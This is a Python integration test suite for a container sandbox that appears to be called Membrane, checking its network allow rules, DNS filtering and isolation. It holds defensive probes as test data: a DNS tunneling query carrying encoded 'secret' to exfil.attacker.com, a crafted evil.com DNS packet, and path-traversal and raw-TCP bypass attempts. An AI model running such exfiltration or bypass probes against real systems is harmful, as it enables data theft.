#!/usr/bin/env python3
"""Integration tests against real Docker/gVisor. Use --list to find a group."""

import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from contextlib import ExitStack
from dataclasses import dataclass, field
import gzip
import hashlib
import json
import mmap
import os
from pathlib import Path
import pty
import re
import select
import shlex
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import termios
import time
import traceback
from typing import Callable

REPO_ROOT = Path(__file__).resolve().parent.parent


class TestFailure(Exception):
    pass


@dataclass
class Context:
    number: int
    membrane_cmd: str
    workdir: Path
    environment: dict
    output: list = field(default_factory=list)
    invocation: int = 0
    last_command: str = ""
    trust_fixtures: bool = True


def check(ctx, condition, description):
    if not condition:
        raise TestFailure(description + "\n" + ctx.last_command)
    ctx.output.append("PASS " + description)


def command_details(args, expected, actual, stdout, stderr):
    return (f"$ {shlex.join(map(str, args))}\n"
            f"expected exit: {expected}; actual exit: {actual}\n"
            f"stdout:\n{stdout}\nstderr:\n{stderr}")


def run(ctx, args, *, cwd=None, env=None, input=None, timeout=120, expected=0):
    """Capture every command; expected=None leaves status checks to the caller."""
    cwd = cwd if cwd is not None else ctx.workdir
    env = env if env is not None else (ctx.environment if ctx else None)
    actual, stdout, stderr = "not started", "", ""
    problem = None
    try:
        with subprocess.Popen(args, start_new_session=True, cwd=cwd, env=env, text=True,
                           stdin=subprocess.PIPE if input is not None else subprocess.DEVNULL,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE) as process:
            try:
                stdout, stderr = process.communicate(input, timeout=timeout)
            except subprocess.TimeoutExpired:
                # Give Membrane and its children time to clean up on SIGTERM.
                try:
                    os.killpg(process.pid, signal.SIGTERM)
                except ProcessLookupError:
                    pass
                try:
                    stdout, stderr = process.communicate(timeout=20)
                except subprocess.TimeoutExpired:
                    try:
                        os.killpg(process.pid, signal.SIGKILL)
                    except ProcessLookupError:
                        pass
                    stdout, stderr = process.communicate()
                problem = f"timed out after {timeout}s"
            actual = process.returncode
    except OSError as error:
        problem = str(error)
    details = command_details(args, expected if expected is not None else "any", actual, stdout, stderr)
    if ctx:
        ctx.last_command = details
        with (ctx.workdir / "commands.log").open("a") as log:
            log.write(f"cwd: {cwd}\n{details}\n\n")
    if problem or (expected is not None and actual != expected):
        label = f"group {ctx.number:02}" if ctx else "warmup"
        raise TestFailure(f"{label}: {problem or 'unexpected exit status'}\n{details}")
    return subprocess.CompletedProcess(args, actual, stdout, stderr)


def membrane(ctx, command, *, options=(), **kwargs):
    """Run an ordinary workload and retain its session ID for logs."""
    trust_fixture(ctx, kwargs.get("cwd", ctx.workdir), kwargs.get("env", ctx.environment))
    ctx.invocation += 1
    return run(ctx, [ctx.membrane_cmd, "--no-global-config",
                     f"--session-id-file={ctx.workdir / f'session-id-{ctx.invocation}'}",
                     *options, "--", *command], **kwargs)


def isolated_home(ctx, home):
    """Keep configuration and trust test-owned, retaining the host Docker/VM."""
    state = home / ".membrane"
    state.mkdir(parents=True)
    (state / "src").symlink_to(REPO_ROOT, target_is_directory=True)
    env = dict(ctx.environment, HOME=str(home))
    env.setdefault("DOCKER_CONFIG", str(Path.home() / ".docker"))
    return env


def trust_fixture(ctx, directory, env):
    """Version-trust existing fixtures; the trust group exercises real approval."""
    if not ctx.trust_fixtures:
        return
    path = Path(directory).resolve() / ".membrane.yaml"
    if not path.exists():
        return
    store = Path(env["HOME"]) / ".membrane/trusted-workspaces.yaml"
    # Never approve arbitrary workspaces or edit real-user decisions.
    path.resolve().relative_to(ctx.workdir.resolve())
    store.resolve().relative_to(ctx.workdir.resolve())
    entries = json.loads(store.read_text())["trusted"] if store.exists() else []
    digest = hashlib.sha256(os.fsencode(path) + b"\0" + path.read_bytes()).hexdigest()
    entries = [entry for entry in entries if entry["path"] != str(path)]
    entries.append({"path": str(path), "hash": "sha256:" + digest})
    # JSON is YAML, as with the mount fixtures below.
    store.write_text(json.dumps({"trusted": entries}))
    store.chmod(0o600)


def config(ctx, contents):
    (ctx.workdir / ".membrane.yaml").write_text(contents)


def http(ctx, description, expected, url, *, method="GET", options=(), curl_options=()):
    command = ["curl", "-svL", "-m", "5"]
    if method != "GET":
        command += ["-X", method]
    # As in the old tests, examine the first verbose HTTP response, even if
    # curl later fails while following a redirect. "HTTP" means any response.
    result = membrane(ctx, [*command, *curl_options, url], options=options, expected=None)
    response = next((line.strip() for line in (result.stdout + result.stderr).splitlines()
                     if "< HTTP" in line), "")
    check(ctx, expected in response, f"{description} (expected {expected}, got {response!r})")


def exit_status(ctx, description, expected, command, *, options=()):
    membrane(ctx, command, options=options, expected=expected)
    check(ctx, True, f"{description} (exit {expected})")


def dns(ctx, description, expected, command):
    result = membrane(ctx, command)
    match = re.search(r"status: ([A-Z]+)", result.stdout)
    status = match.group(1) if match else "no DNS status"
    check(ctx, status == expected, f"{description} (expected {expected}, got {status})")


def group_1(ctx):
    config(ctx, """allow:
  - httpbin.org
""")
    http(ctx, '1A plain hostname GET / passthrough', '200',
         'https://httpbin.org/anything/root')
    http(ctx, '1B plain hostname POST / passthrough (origin decides)', 'HTTP',
         'https://httpbin.org/anything/root', method='POST')
    exit_status(ctx, '1C session CA remains trusted in year 9999', 0,
                ['sh', '-c', 'openssl verify -attime "$(date -u -d 9999-01-01 +%s)" '
                 '-CAfile /etc/ssl/certs/ca-certificates.crt /membrane-session/ca.crt'])


def group_2(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org/anything/posts
""")
    http(ctx, '2A bare URL entry GET /anything/posts/ allowed', '200',
         'https://httpbin.org/anything/posts/')
    http(ctx, '2B bare URL entry GET / blocked', '403',
         'https://httpbin.org/')
    http(ctx, '2C bare URL entry POST /anything/posts/ allowed (no method constraint)', 'HTTP',
         'https://httpbin.org/anything/posts/', method='POST')


def group_3(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org
    http:
      - methods: [GET]
""")
    http(ctx, '3A method constraint GET / allowed', '200',
         'https://httpbin.org/anything/root')
    http(ctx, '3B method constraint POST / blocked', '403',
         'https://httpbin.org/anything/root', method='POST')


def group_4(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org/anything/posts
    http:
      - methods: [GET]
""")
    http(ctx, '4A method+url_path GET /anything/posts/ allowed', '200',
         'https://httpbin.org/anything/posts/')
    http(ctx, '4B method+url_path GET /anything/posts/on-the-money/ allowed', '200',
         'https://httpbin.org/anything/posts/on-the-money/')
    http(ctx, '4C method+url_path POST /anything/posts/ blocked (wrong method)', '403',
         'https://httpbin.org/anything/posts/', method='POST')
    http(ctx, '4D method+url_path GET / blocked (outside url_path)', '403',
         'https://httpbin.org/')


def group_5(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org
    http:
      - methods: [GET]
        paths:
          - /anything/posts
""")
    http(ctx, '5A absolute path GET /anything/posts/ allowed', '200',
         'https://httpbin.org/anything/posts/')
    http(ctx, '5B absolute path GET / blocked', '403',
         'https://httpbin.org/')
    http(ctx, '5C absolute path POST /anything/posts/ blocked (wrong method)', '403',
         'https://httpbin.org/anything/posts/', method='POST')


def group_6(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org/anything/posts
    http:
      - methods: [GET]
        paths:
          - on-the-money
""")
    http(ctx, '6A relative path GET /anything/posts/on-the-money/ allowed', '200',
         'https://httpbin.org/anything/posts/on-the-money/')
    http(ctx, '6B relative path GET / blocked (outside dest path)', '403',
         'https://httpbin.org/')


def group_7(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org
    http:
      - methods: [GET]
        paths:
          - /anything/posts
      - methods: [GET]
        paths:
          - /anything/about
      - methods: [GET, POST]
        paths:
          - /anything/edit
          - /anything/update
""")
    http(ctx, '7A multiple rules GET /anything/posts/ allowed (rule 1)', '200',
         'https://httpbin.org/anything/posts/')
    http(ctx, '7B multiple rules GET /anything/about allowed (rule 2)', '200',
         'https://httpbin.org/anything/about')
    http(ctx, '7C multiple rules GET / blocked (no rule matches)', '403',
         'https://httpbin.org/')
    http(ctx, '7D multiple rules POST /anything/posts/ blocked (wrong method)', '403',
         'https://httpbin.org/anything/posts/', method='POST')
    for method in ('GET', 'POST'):
        for path in ('/anything/edit', '/anything/update'):
            http(ctx, f'7E multiple methods/paths {method} {path} allowed', '200',
                 'https://httpbin.org' + path, method=method)
    http(ctx, '7F multiple methods/paths PUT blocked (wrong method)', '403',
         'https://httpbin.org/anything/edit', method='PUT')


def group_8(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org/anything/posts
  - dest: https://httpbin.org/anything/about
""")
    http(ctx, '8A multiple entries GET /anything/posts/ allowed', '200',
         'https://httpbin.org/anything/posts/')
    http(ctx, '8B multiple entries GET /anything/about allowed', '200',
         'https://httpbin.org/anything/about')
    http(ctx, '8C multiple entries GET / blocked', '403',
         'https://httpbin.org/')


def group_9(ctx):
    config(ctx, "")
    exit_status(ctx, '9A host not in allow list fails', 6,
                ['curl', '-sf', '-m', '5', 'https://example.com'])


def group_10(ctx):
    http(ctx, '10A CLI bare URL GET /anything/posts/ allowed', '200',
         'https://httpbin.org/anything/posts/', options=['--allow=https://httpbin.org/anything/posts'])
    http(ctx, '10B CLI bare URL GET / blocked', '403',
         'https://httpbin.org/', options=['--allow=https://httpbin.org/anything/posts'])
    http(ctx, '10C CLI plain hostname GET / passthrough', '200',
         'https://httpbin.org/anything/root', options=['--allow=httpbin.org'])


def group_11(ctx):
    config(ctx, """allow:
  - github.com
""")
    dns(ctx, '11A DNS allowed domain resolves', 'NOERROR', ['dig', 'github.com'])
    dns(ctx, '11B DNS blocked domain gets NXDOMAIN', 'NXDOMAIN', ['dig', 'google.com'])
    # c2VjcmV0Cg== is base64("secret\n"), the old tunneling payload.
    dns(ctx, '11C DNS tunneling attempt gets NXDOMAIN', 'NXDOMAIN', ['dig', 'c2VjcmV0Cg==.exfil.attacker.com'])
    exit_status(ctx, '11D DNS direct resolver bypass blocked', 9,
                ['dig', '@8.8.8.8', 'github.com'], options=['--allow=github.com'])


def group_12(ctx):
    for trailing_slash in ('', '/'):
        prefix = '/anything/v1' + trailing_slash
        for name, rule, restricted in (
            ('absolute', f"""  - dest: https://httpbin.org
    http:
      - methods: [GET]
        paths: [{prefix}]
""", True),
            ('relative', f"""  - dest: https://httpbin.org/anything{trailing_slash}
    http:
      - methods: [GET]
        paths: [v1{trailing_slash}]
""", True),
            ('URL-only', f"  - dest: https://httpbin.org{prefix}\n", False),
            ('URL with methods', f"""  - dest: https://httpbin.org{prefix}
    http:
      - methods: [GET]
""", True),
            # An explicit empty list exercises the addon's no-HTTP-rules branch.
            ('URL without HTTP constraints', f"""  - dest: https://httpbin.org{prefix}
    http: []
""", False),
        ):
            config(ctx, 'allow:\n' + rule)
            for path, expected in (
                ('/anything/v1', '200'),
                ('/anything/v1/', '200'),
                ('/anything/v1/models', '200'),
                ('/anything/v10', '403'),
                ('/anything/v1extra', '403'),
                ('/anything/v1-evil', '403'),
            ):
                http(ctx, f'12 {name} prefix {prefix!r} GET {path}', expected,
                     'https://httpbin.org' + path)
            http(ctx, f'12 {name} prefix {prefix!r} POST method check',
                 '403' if restricted else '200',
                 'https://httpbin.org/anything/v1/', method='POST')

    for constraints in ('http: [{methods: [GET], paths: [/]}]',
                        'http: [{methods: [GET]}]', 'http: []'):
        config(ctx, f'allow:\n  - dest: https://httpbin.org/\n    {constraints}\n')
        for path in ('/', '/anything/root', '/anything/root/'):
            http(ctx, f'12 root prefix with {constraints} GET {path}', '200',
                 'https://httpbin.org' + path)


def https_policy(ctx, *, by_ip=False, port=443, path="/anything/posts"):
    # The peer needs an address before the CLI parses a /32 rule. Pre-create
    # the handler's external bridge and let Docker DNS resolve the peer alias.
    # The agent still has only its normal, isolated internal network.
    host = "origin.test"
    network = ctx.workdir.name
    with ExitStack() as cleanup:
        run(ctx, ["docker", "network", "create", network])
        cleanup.callback(run, ctx, ["docker", "network", "rm", network])
        peer = run(ctx, ["docker", "run", "-d", "--runtime=runc", "--network", network,
                         "--network-alias", host, "-w", "/tmp", "--entrypoint=python3",
                         "membrane-handler", "-c", (REPO_ROOT / "scripts/testdata/https-peer.py").read_text(),
                         host, str(port)]).stdout.strip()
        cleanup.callback(run, ctx, ["docker", "rm", "-f", peer])
        ip = inspect(ctx, peer)["NetworkSettings"]["Networks"][network]["IPAddress"]
        cert = run(ctx, ["docker", "exec", peer, "timeout", "10", "sh", "-ec",
                         "until test -f ready; do sleep .1; done; cat cert.pem"]).stdout
        config(ctx, json.dumps({"dns_resolver": "127.0.0.11", "allow": [
            {"dest": ip if by_ip else host, "http": [{"methods": ["GET"], "paths": [path]}]}]}))
        env = session_docker_env(ctx, external=network)
        with Session(ctx, ctx.workdir, ["sh", "-ec",
                     "touch ready; until test -f continue; do sleep .1; done"],
                     env=env) as session:
            session.wait_for("ready")
            handler = "membrane-handler-" + session.id
            source = inspect(ctx, handler)["NetworkSettings"]["Networks"][network]["IPAddress"]
            # Trust only the disposable origin in this handler. The client
            # still verifies the intercepted certificate against the session CA.
            run(ctx, ["docker", "exec", "-i", handler, "sh", "-ec",
                      'cat >> "$(python3 -m certifi)"'], input=cert)
            curl = ["docker", "exec", "--user", "agent", "membrane-agent-" + session.id,
                    "curl", "-sS", "-m", "5", "-w", "%{http_code} %{remote_ip}"]
            if by_ip:
                curl += ["--resolve", f"{host}:{port}:{ip}"]
            for method, target, status in (("GET", path + "/", 200), ("GET", "/", 403),
                                           ("POST", path + "/", 403)):
                response = run(ctx, [*curl, "-X", method, f"https://{host}:{port}{target}"])
                body, _, result = response.stdout.rpartition("\n")
                check(ctx, result == f"{status} {ip}" and
                      (body == "fixture response" if status == 200 else body.startswith("Blocked by Membrane:")),
                      f"{method} {target} on {ip}:{port} returned {status} and expected body")
            if not by_ip:
                names = run(ctx, ["docker", "exec", handler, "cat", "/tmp/membrane-dns-map.json"])
                check(ctx, json.loads(names.stdout).get(ip) == host, "handler DNS proxy resolved the origin")
            session.release()
            session.wait()
        authority = host if port == 443 else f"{host}:{port}"
        requests = run(ctx, ["docker", "logs", peer]).stdout.splitlines()
        check(ctx, requests == [f"{source} {host} {authority} GET {path}/"],
              "only the allowed request reached the peer with the expected handler IP, SNI and Host")


def group_13(ctx):
    https_policy(ctx)


def group_14(ctx):
    filesystem_case(ctx, sealed=True)


def group_15(ctx):
    https_policy(ctx, by_ip=True)


def group_16(ctx):
    config(ctx, "allow:\n  - github.com\n")
    result = membrane(ctx, ["python3", "-c", r'''
import socket, struct, subprocess
routes = subprocess.check_output(["ip", "route"]).decode()
gateway = next(line.split()[2] for line in routes.splitlines() if "default" in line)
names = ["github.com", "evil.com"]
packet = struct.pack("!HHHHHH", 0x1234, 0x0100, len(names), 0, 0, 0)
for name in names:
    for part in name.split("."):
        packet += bytes([len(part)]) + part.encode()
    packet += b"\x00" + struct.pack("!HH", 1, 1)
with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
    sock.settimeout(3)
    sock.sendto(packet, (gateway, 53))
    response, _ = sock.recvfrom(512)
print("RCODE", response[3] & 0x0F)
'''])
    check(ctx, "RCODE 3" in result.stdout,
          "16A multi-question DNS packet blocked (NXDOMAIN)")


def group_17(ctx):
    config(ctx, """allow:
  - 8.8.8.8
""")
    exit_status(ctx, '17A UDP blocked by default to allowed IP', 9,
                ['dig', '@8.8.8.8', 'github.com'])
    http(ctx, '17B TCP still works to allowed IP', 'HTTP',
         'https://8.8.8.8/')
    config(ctx, """allow:
  - dest: 8.8.8.8
    ports: [53/udp]
""")
    exit_status(ctx, '17C UDP opt-in allows DNS', 0,
                ['dig', '@8.8.8.8', 'github.com'])


def group_18(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org
    http:
      - methods: [GET]
        paths:
          - /anything/posts
""")
    http(ctx, '18A dot-segment traversal blocked', '403',
         'https://httpbin.org/anything/posts/../', curl_options=['--path-as-is'])
    http(ctx, '18B double dot-segment blocked', '403',
         'https://httpbin.org/anything/posts/on-the-money/../../', curl_options=['--path-as-is'])
    http(ctx, '18C percent-encoded traversal outside allowed path blocked', '403',
         'https://httpbin.org/anything/posts/%2e%2e/', curl_options=['--path-as-is'])
    http(ctx, '18D double-encoded traversal outside allowed path blocked', '403',
         'https://httpbin.org/anything/posts/%252e%252e/', curl_options=['--path-as-is'])
    http(ctx, '18E normal path still allowed', '200',
         'https://httpbin.org/anything/posts/')


def group_19(ctx):
    config(ctx, """allow:
  - dest: github.com
    http:
      - methods: [GET]
        paths:
          - /
""")
    exit_status(ctx, '19A raw TCP blocked to host with http-only rules', 1,
                ["bash", "-c", 'sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH'])
    config(ctx, """allow:
  - github.com
""")
    exit_status(ctx, '19B raw TCP allowed to plain hostname', 0,
                ["bash", "-c", 'sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH'])
    config(ctx, """allow:
  - dest: github.com
    http:
      - methods: [GET]
        paths:
          - /
  - dest: github.com
    ports: [22/tcp]
""")
    exit_status(ctx, '19C raw TCP allowed on explicitly permitted port alongside http rules', 0,
                ["bash", "-c", 'sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH'])


def group_20(ctx):
    config(ctx, """allow:
  - dest: https://httpbin.org/anything/posts
    http:
      - methods: [GET]
        paths:
          - on-the-money
""")
    http(ctx, '20A URL+http GET /anything/posts/on-the-money/ allowed', '200',
         'https://httpbin.org/anything/posts/on-the-money/')
    http(ctx, '20B URL+http GET /anything/posts/ blocked (outside path constraint)', '403',
         'https://httpbin.org/anything/posts/')
    http(ctx, '20C URL+http POST /anything/posts/on-the-money/ blocked (wrong method)', '403',
         'https://httpbin.org/anything/posts/on-the-money/', method='POST')
    http(ctx, '20D URL+http GET / blocked (outside url prefix)', '403',
         'https://httpbin.org/')


def group_21(ctx):
    ip = socket.gethostbyname('github.com')
    config(ctx, f"""allow:
  - dest: {ip}
    http:
      - methods: [GET]
        paths:
          - /
""")
    exit_status(ctx, '21A CIDR http-only rules block raw TCP', 1,
                ["bash", "-c", f'sleep 3 | ncat -w3 {ip} 22 2>&1 | grep -q SSH'])
    http(ctx, '21B CIDR http rules still allow HTTP', '200',
         'https://github.com/', curl_options=['--resolve', f'github.com:443:{ip}'])


def group_22(ctx):
    https_policy(ctx, port=8443, path="/allowed")


def group_23(ctx):
    config(ctx, """allow:
  - "*.httpbin.org"
""")
    exit_status(ctx, '23A host pattern *.httpbin.org blocks apex httpbin.org', 6,
                ['curl', '-sf', '-m', '5', 'https://httpbin.org/'])
    config(ctx, """allow:
  - "*.github.com"
""")
    http(ctx, '23B host pattern *.github.com allows api.github.com', '200',
         'https://api.github.com/')
    exit_status(ctx, '23C host pattern *.github.com blocks apex github.com', 6,
                ['curl', '-sf', '-m', '5', 'https://github.com/'])


def group_24(ctx):
    config(ctx, """allow:
  - "*"
""")
    http(ctx, '24A bare * allows arbitrary host', '200',
         'https://httpbin.org/anything/root')
    http(ctx, '24B bare * allows another arbitrary host', '200',
         'https://api.github.com/')
    config(ctx, """allow:
  - dest: "*"
    ports: [443/tcp]
""")
    exit_status(ctx, '24C bare * with ports:[443/tcp] blocks SSH port 22', 1,
                ["bash", "-c", 'sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH'])
    http(ctx, '24D bare * with ports:[443/tcp] allows HTTPS', '200',
         'https://httpbin.org/anything/root')

class Session:
    """A live workload with file readiness gates, optional terminal, and cleanup.

    Prepare directory first, then use with Session(...) (or ExitStack) so every
    started process is stopped even when a host-side assertion fails.
    """

    def __init__(self, ctx, directory, command, *, options=(), env=None, terminal=False, name=""):
        self.ctx, self.directory = ctx, directory
        self.idfile = directory / ("session-id-" + name if name else "session-id")
        self.logfile = directory / ("output-" + name + ".log" if name else "output.log")
        self.args = [ctx.membrane_cmd, "--no-global-config",
                     f"--session-id-file={self.idfile}", *options, "--", *command]
        self.env = env if env is not None else ctx.environment
        self.use_terminal = terminal
        self.terminal = None
        self.terminal_state = None
        self.process = None
        self.log = None

    def __enter__(self):
        trust_fixture(self.ctx, self.directory, self.env)
        try:
            self.log = self.logfile.open("w")
            if self.use_terminal:
                self.terminal = pty.openpty()
                self.terminal_state = termios.tcgetattr(self.terminal[1])
            self.process = subprocess.Popen(
                self.args, start_new_session=True, cwd=self.directory, env=self.env,
                stdin=self.terminal[1] if self.terminal else subprocess.DEVNULL,
                stdout=self.log, stderr=self.log)
        except OSError as error:
            self.close()
            raise TestFailure(f"group {self.ctx.number}: {error}\n" + command_details(
                self.args, "started", "not started", "", "")) from error
        return self

    def __exit__(self, kind, error, tb):
        try:
            self.close()
        except Exception as cleanup_error:
            if error is None:
                raise
            # A cleanup failure must not hide the workload failure being debugged.
            self.ctx.output.append(f"FAIL session cleanup for {self.directory}: {cleanup_error}")

    @property
    def id(self):
        return self.idfile.read_text().strip()

    def output(self):
        return self.logfile.read_text()

    def details(self, expected):
        return command_details(self.args, expected, self.process.poll(),
                               self.output(), "(merged into stdout)")

    def wait_for(self, marker, timeout=90):
        deadline = time.monotonic() + timeout
        while not (self.directory / marker).exists():
            if self.process.poll() is not None or time.monotonic() > deadline:
                raise TestFailure(f"group {self.ctx.number}: session did not reach {marker}\n"
                                  + self.details("running until ready"))
            time.sleep(0.1)

    def release(self, marker="continue"):
        (self.directory / marker).touch()

    def wait(self, expected=0, timeout=90):
        try:
            code = self.process.wait(timeout=timeout)
        except subprocess.TimeoutExpired:
            raise TestFailure(f"group {self.ctx.number}: session timed out after {timeout}s\n"
                              + self.details(expected)) from None
        details = self.details(expected)
        self.ctx.last_command = details
        with (self.ctx.workdir / "commands.log").open("a") as log:
            log.write(details + "\n\n")
        if expected is not None and code != expected:
            raise TestFailure(f"group {self.ctx.number}: unexpected session exit\n" + details)
        if expected is not None:
            check(self.ctx, True, f"{self.directory.name}: exit {code}")
        return self.output()

    def close(self):
        try:
            if self.process is not None:
                try:
                    os.killpg(self.process.pid, signal.SIGTERM)
                except ProcessLookupError:
                    pass
                try:
                    self.process.wait(timeout=20)
                except subprocess.TimeoutExpired:
                    pass
                # Membrane gets the first chance to clean up; reap leftover CLI
                # children even if the leader has already exited.
                try:
                    os.killpg(self.process.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                self.process.wait()
        finally:
            if self.log is not None:
                self.log.close()
            if self.terminal:
                try:
                    if self.terminal_state is not None:
                        termios.tcsetattr(self.terminal[1], termios.TCSANOW, self.terminal_state)
                finally:
                    for fd in self.terminal:
                        os.close(fd)
                    self.terminal = None


def inspect(ctx, name):
    return json.loads(run(ctx, ["docker", "inspect", name]).stdout)[0]


def check_handler(ctx, session, policy=False):
    data = inspect(ctx, "membrane-handler-" + session.id)
    cfg = data["HostConfig"]
    caps = {c.removeprefix("CAP_") for c in cfg.get("CapAdd") or []}
    expected = {"NET_ADMIN", "BPF", "PERFMON"} if policy else {"NET_ADMIN"}
    check(ctx, cfg["Runtime"] == "runc" and caps == expected and not cfg["Privileged"] and cfg["PidMode"] != "host"
          and cfg["CgroupnsMode"] == "private", "handler capabilities and namespaces")
    mounts = {m["Destination"]: m for m in data["Mounts"]}
    check(ctx, "/sys/fs/cgroup" not in mounts
          and "/sys/kernel/tracing" not in mounts and "/trace" not in mounts,
          "no partial syscall tracing or broad cgroup mount")
    parent = inspect(ctx, "membrane-agent-" + session.id)["HostConfig"]["CgroupParent"]
    check(ctx, mounts["/workload-cgroup"]["Source"] == "/sys/fs/cgroup/" + parent.lstrip("/")
          and mounts["/workload-cgroup"]["RW"]
          and "MEMBRANE_TARGET_CGROUP=/workload-cgroup" in data["Config"]["Env"],
          "handler control is scoped to its workload cgroup")
    check(ctx, "/policy-pins" not in mounts and "/sys/fs/bpf" not in mounts,
          "no bpffs or policy pin mount")
    lsms = mounts.get("/active-lsms")
    check(ctx, (lsms is not None) == policy and "/sys/kernel/security" not in mounts
          and (not policy or (lsms["Source"] == "/sys/kernel/security/lsm" and not lsms["RW"])),
          "only filesystem policy mounts the read-only active LSM list")
    if policy:
        roots = [m for path, m in mounts.items() if path.startswith("/policy-roots/")]
        check(ctx, roots and all(not m["RW"] for m in roots)
              and "/etc/membrane/policy.json" in mounts and not mounts["/etc/membrane/policy.json"]["RW"],
              "trusted enrollment mounts")
    return data


def cgroup_names(session_id):
    if sys.platform == "darwin":
        return "membrane-" + session_id, "membrane" + session_id + ".slice"
    name = f"membraneu{os.getuid()}s{session_id}"
    return name, name + ".slice"


def cleaned(ctx, session, prefix=""):
    host_prefix = host_root()
    resources = (("container", prefix + "membrane-agent"), ("container", prefix + "membrane-handler"),
                 ("container", "membrane-link"), ("network", "membrane-external"), ("volume", "membrane-session"))
    check(ctx, all(run(ctx, ["docker", kind, "inspect", name + "-" + session.id], expected=None).returncode != 0
              for kind, name in resources), session.directory.name + ": session Docker resources removed")
    check(ctx, all(run(ctx, [*host_prefix, "test", "!", "-d", "/sys/fs/cgroup/" + name], expected=None).returncode == 0
              for name in cgroup_names(session.id)),
          session.directory.name + ": session parent removed")
    if sys.platform == "darwin" or os.access("/sys/fs/bpf", os.X_OK):
        check(ctx, run(ctx, [*host_root(), "test", "!", "-d", "/sys/fs/bpf/membrane/" + session.id], expected=None).returncode == 0,
              session.directory.name + ": no policy pin directory created")
    else:
        ctx.output.append(f"SKIP {session.directory.name}: policy pin directory check requires access to /sys/fs/bpf")


def build_session_workload(ctx):
    info = json.loads(run(ctx, ["docker", "info", "--format", "{{json .}}"]).stdout)
    check(ctx, "membrane-runsc" in info["Runtimes"], "gVisor runtime available")
    ctx.output.append("ENV kernel=" + info["KernelVersion"] + " driver=" + info["CgroupDriver"] + " cgroup=" + info["CgroupVersion"])
    arch = {"aarch64": "arm64", "x86_64": "amd64"}.get(info["Architecture"], info["Architecture"])
    run(ctx, ["go", "build", "-buildvcs=false", "-o", str(ctx.workdir / "session-workload"),
              str(REPO_ROOT / "scripts/testdata/session-workload.go")],
        env=dict(ctx.environment, CGO_ENABLED="0", GOOS="linux", GOARCH=arch))


def session_docker_env(ctx, *, external=None):
    # Pass through to real Docker. Hold one start to inspect pre-workload state;
    # separately remove policy capabilities to exercise a real loader failure.
    wrapper = ctx.workdir / "bin"
    wrapper.mkdir()
    shim = wrapper / "docker"
    shim.write_text(f'''#!{sys.executable}
import os, sys, time, subprocess
from pathlib import Path
args = sys.argv[1:]
if os.getenv("FAIL_RELEASE") and args[0] == "exec" and args[-2:] == ["touch", "/membrane-session/runtime-ready"]:
    sys.exit("injected readiness failure")
artifacts = os.getenv("BPF_FAILURE_ARTIFACTS")
if artifacts and args[0] == "create":
    (Path(artifacts) / "agent-created").touch()
if artifacts and args[0] == "rm" and args[-1].startswith("membrane-handler-"):
    logs = subprocess.run([{shutil.which("docker")!r}, "logs", args[-1]], capture_output=True, text=True)
    (Path(artifacts) / "failed-handler.log").write_text(logs.stdout + logs.stderr)
if args[0] == "run" and "--name" in args and "membrane-handler" in args and "--cgroupns=private" in args:
    if {external!r}:
        args[args.index("--network") + 1] = {external!r}
    if os.getenv("FAIL_BPF"):
        args = [a for a in args if a not in ("--cap-add=BPF", "--cap-add=PERFMON")]
    if os.getenv("TEST_LSM_FILE"):
        args = [a.replace("src=/sys/kernel/security/lsm,", "src=" + os.environ["TEST_LSM_FILE"] + ",") for a in args]
# Observe the subtree before the handler's own shutdown can drain it.
if args[0] == "stop" and args[-1].startswith("membrane-handler-") and os.getenv("CHECK_START"):
    if subprocess.run([{shutil.which("docker")!r}, "exec", args[-1], "sh", "-ec",
                       "test -f /tmp/tracer-ready && grep -qx 'populated 0' /workload-cgroup/cgroup.events"]).returncode == 0:
        (Path(os.environ["CHECK_START"]) / "drained").touch()
if args[0] == "start" and os.getenv("CHECK_START"):
    gate = Path(os.environ["CHECK_START"])
    (gate / "before-start").touch()
    deadline = time.monotonic() + 90
    while not (gate / "start").exists():
        if time.monotonic() >= deadline:
            sys.exit("test start gate timed out")
        time.sleep(0.05)
os.execv({shutil.which("docker")!r}, ["docker"] + args)
''')
    shim.chmod(0o755)
    return dict(ctx.environment, PATH=str(wrapper) + os.pathsep + ctx.environment["PATH"])


def held_session(ctx, name, *, dind=False, env=None, terminal=False):
    directory = ctx.workdir / name
    directory.mkdir()
    shutil.copy2(ctx.workdir / "session-workload", directory / "session-workload")
    command = ["./session-workload", "tty" if terminal else "hold"]
    if dind:
        (directory / ".membrane.yaml").write_text("readonly: [session-workload]\n")
        # Keep a nested descendant alive when the outer workload exits.
        command = ["bash", "-eo", "pipefail", "-c", """
./session-workload hold
tar cf - session-workload | docker import - session-test
docker run --rm session-test /session-workload
echo 'inner command completed'
docker run -d --name held session-test /session-workload hold
docker inspect -f 'held running={{.State.Running}}' held
"""]
    return Session(ctx, directory, command, env=env, terminal=terminal)


def group_25(ctx):
    base = ctx.workdir
    host_prefix = host_root()
    build_session_workload(ctx)
    env = session_docker_env(ctx)
    with ExitStack() as sessions:
        a = sessions.enter_context(held_session(
            ctx, "session-a", dind=True, env=dict(env, CHECK_START=str(base / "session-a"))))
        a.wait_for("before-start")
        agent, handler = inspect(ctx, "membrane-agent-" + a.id), check_handler(ctx, a, policy=True)
        # A writable agent mount would let a guest forge the trusted startup signal.
        for container, writable in ((handler, True), (agent, False)):
            mount = next(m for m in container["Mounts"] if m["Destination"] == "/membrane-session")
            check(ctx, mount["Name"] == "membrane-session-" + a.id and mount["RW"] == writable,
                  "session volume access for " + container["Name"])
        parent = agent["HostConfig"]["CgroupParent"]
        cgroup = "/sys/fs/cgroup/" + parent.lstrip("/")
        check(ctx, agent["State"]["Status"] == "created" and agent["State"]["Pid"] == 0
              and bool(parent) and handler["HostConfig"]["CgroupParent"] != parent
              and run(ctx, [*host_prefix, "test", "-d", cgroup], expected=None).returncode == 0, "session parent exists before workload, outside handler")
